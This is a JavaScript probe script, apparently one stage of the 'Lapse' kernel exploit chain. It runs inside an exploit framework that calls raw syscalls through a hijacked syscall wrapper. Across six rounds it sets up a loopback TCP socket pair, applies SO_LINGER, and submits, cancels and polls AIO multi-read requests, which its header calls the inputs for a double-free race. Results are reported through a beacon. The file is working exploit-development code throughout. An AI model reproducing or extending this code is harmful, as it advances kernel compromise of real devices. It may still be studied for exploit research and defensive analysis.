// probe188 — Lapse Stage 1 setup (TCP + AIO multi-read), no deletes.
//
// Validates the race's inputs without risking a double free:
//   round 0: listen = socket(AF_INET, SOCK_STREAM, 0)
//   round 1: bind(127.0.0.1:0) / getsockname / listen(1)
//   round 2: client = socket(AF_INET, SOCK_STREAM, 0)
//   round 3: connect / accept / SO_LINGER(1,1)
//   round 4: reqs[2].fd = client; aio_submit_cmd(MULTI_READ, reqs, 3);
//            aio_multi_cancel; aio_multi_poll; close(client)
//   round 5: getsockopt(conn, TCP_INFO)
//
// Expected: P188 listen=..|client=..|conn=..|ids=..|cancel=..|poll=..|tcp_state=..
const p188_SYS_SOCKET = 0x61;
const p188_SYS_BIND = 0x68;
const p188_SYS_CONNECT = 0x62;
const p188_SYS_ACCEPT = 0x1e;
const p188_SYS_LISTEN = 0x6a;
const p188_SYS_GETSOCKNAME = 0x20;
const p188_SYS_SETSOCKOPT = 0x69;
const p188_SYS_GETSOCKOPT = 0x76;
const p188_SYS_CLOSE = 6;
const p188_SYS_AIO_SUBMIT = 0x29d;
const p188_SYS_AIO_CANCEL = 0x29a;
const p188_SYS_AIO_POLL = 0x298;
const p188_AF_INET = 2;
const p188_SOCK_STREAM = 1;
const p188_SOL_SOCKET = 0xffff;
const p188_SO_LINGER = 0x80;
const p188_IPPROTO_TCP = 6;
const p188_TCP_INFO = 0x20;
const p188_AIO_MULTI_READ = 0x1001;

globalThis.POC_ROUNDS = 6;
globalThis.POC_QUIET = false;

let p188_server = 0;
let p188_linger = 0;
let p188_reqs = 0;
let p188_ids = 0;
let p188_errors = 0;
let p188_info = 0;
let p188_info_len = 0;
let p188_addr_len = 0;
let p188_listen = 0;
let p188_client = 0;
let p188_conn = 0;

function p188_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p188_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return 0;
  return Number(prev[index]);
}

function poc_prepare() {
  p188_server = malloc(16);
  p188_linger = malloc(8);
  p188_reqs = malloc(0x28 * 3);
  p188_ids = malloc(4 * 3);
  p188_errors = malloc(4 * 3);
  p188_info = malloc(0x100);
  p188_info_len = malloc(4);
  p188_addr_len = malloc(4);

  // sockaddr_in: sin_len=0, sin_family=AF_INET, sin_port=0, sin_addr=127.0.0.1
  write8(p188_server, 0);
  write8(p188_server + 1, p188_AF_INET);
  write16(p188_server + 2, 0);
  write32(p188_server + 4, 0x0100007f);

  write32(p188_linger, 1);
  write32(p188_linger + 4, 1);
  for (let i = 0; i < 3; i++) {
    write32(p188_reqs + i * 0x28 + 0x20, 0xffffffff);
    write32(p188_ids + i * 4, 0);
    write32(p188_errors + i * 4, 0);
  }
  for (let i = 0; i < 0x100; i++) write8(p188_info + i, 0);
  write32(p188_info_len, 0x100);
  write32(p188_addr_len, 16);

  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [{ rax: p188_SYS_SOCKET, address: T.syscall_wrapper, args: [p188_AF_INET, p188_SOCK_STREAM, 0], tag: 'listen_sock' }];
  }

  if (round === 1) {
    p188_listen = p188_prev(1);
    return [
      { rax: p188_SYS_BIND, address: T.syscall_wrapper, args: [p188_listen, p188_server, 16], tag: 'bind' },
      { rax: p188_SYS_GETSOCKNAME, address: T.syscall_wrapper, args: [p188_listen, p188_server, p188_addr_len], tag: 'getsockname' },
      { rax: p188_SYS_LISTEN, address: T.syscall_wrapper, args: [p188_listen, 1], tag: 'listen' },
    ];
  }

  if (round === 2) {
    return [{ rax: p188_SYS_SOCKET, address: T.syscall_wrapper, args: [p188_AF_INET, p188_SOCK_STREAM, 0], tag: 'client_sock' }];
  }

  if (round === 3) {
    p188_client = p188_prev(1);
    return [
      { rax: p188_SYS_CONNECT, address: T.syscall_wrapper, args: [p188_client, p188_server, 16], tag: 'connect' },
      { rax: p188_SYS_ACCEPT, address: T.syscall_wrapper, args: [p188_listen, 0, 0], tag: 'accept' },
      { rax: p188_SYS_SETSOCKOPT, address: T.syscall_wrapper, args: [p188_client, p188_SOL_SOCKET, p188_SO_LINGER, p188_linger, 8], tag: 'linger' },
    ];
  }

  if (round === 4) {
    p188_conn = p188_prev(2);
    write32(p188_reqs + 2 * 0x28 + 0x20, p188_client);
    return [
      { rax: p188_SYS_AIO_SUBMIT, address: T.syscall_wrapper, args: [p188_AIO_MULTI_READ, p188_reqs, 3, 3, p188_ids], tag: 'aio_submit' },
      { rax: p188_SYS_AIO_CANCEL, address: T.syscall_wrapper, args: [p188_ids, 3, p188_errors], tag: 'aio_cancel' },
      { rax: p188_SYS_AIO_POLL, address: T.syscall_wrapper, args: [p188_ids, 3, p188_errors], tag: 'aio_poll' },
      { rax: p188_SYS_CLOSE, address: T.syscall_wrapper, args: [p188_client], tag: 'close_client' },
    ];
  }

  write32(p188_info_len, 0x100);
  return [
    { rax: p188_SYS_GETSOCKOPT, address: T.syscall_wrapper, args: [p188_conn, p188_IPPROTO_TCP, p188_TCP_INFO, p188_info, p188_info_len], tag: 'tcp_info' },
  ];
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 6;
}

function poc_finish() {
  beacon(
    'P188',
    `listen=${p188_listen}|client=${p188_client}|conn=${p188_conn}|ids=${p188_u32(p188_ids).toString(16)},${p188_u32(p188_ids + 4).toString(16)},${p188_u32(p188_ids + 8).toString(16)}|errs=${p188_u32(p188_errors).toString(16)},${p188_u32(p188_errors + 4).toString(16)},${p188_u32(p188_errors + 8).toString(16)}|info_len=${p188_u32(p188_info_len)}|tcp_state=${p188_u32(p188_info)}`,
  );
}
